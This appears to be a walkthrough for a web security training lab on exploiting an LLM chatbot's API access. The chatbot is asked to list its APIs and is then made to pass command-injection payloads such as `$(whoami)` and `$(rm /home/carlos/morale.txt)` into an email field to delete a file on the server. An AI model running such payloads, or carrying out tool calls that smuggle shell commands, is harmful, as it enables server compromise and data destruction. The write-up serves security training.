# Exploiting vulnerabilities in LLM APIs

## Description
This lab contains an OS command injection vulnerability that can be exploited via its APIs. You can call these APIs via the LLM. To solve the lab, delete the morale.txt file from Carlos' home directory.

## Solution
1. In Live chat, ask the LLM **what APIs it has access to**. The LLM responds that it can access APIs controlling the following functions:
Password Reset
Newsletter Subscription
Product Information
2. Consider the following points:
You will probably need remote code execution to delete Carlos' morale.txt file. APIs that send emails sometimes use operating system commands that offer a pathway to RCE.
You don't have an account so testing the password reset will be tricky. The Newsletter Subscription API is a better initial testing target.
3. Ask the LLM **what arguments the Newsletter Subscription API takes**.
4. Ask the LLM to call the Newsletter Subscription API with the argument `attacker@YOUR-EXPLOIT-SERVER-ID.exploit-server.net`.
5. Click Email client and observe that a subscription confirmation has been sent to the email address as requested. This proves that you can use the LLM to interact with the Newsletter Subscription API directly.
6. Ask the LLM to call the Newsletter Subscription API with the argument `$(whoami)@YOUR-EXPLOIT-SERVER-ID.exploit-server.net`.
7. Click Email client and observe that the resulting email was sent to `carlos@YOUR-EXPLOIT-SERVER-ID.exploit-server.net`. This suggests that the `whoami` command was executed successfully, indicating that remote code execution is possible.
8. Ask the LLM to call the Newsletter Subscription API with the argument `$(rm /home/carlos/morale.txt)@YOUR-EXPLOIT-SERVER-ID.exploit-server.net`. The resulting API call causes the system to delete Carlos' morale.txt file, solving the lab.
![Picture](lab01-01.png)

## Question


## Conclusion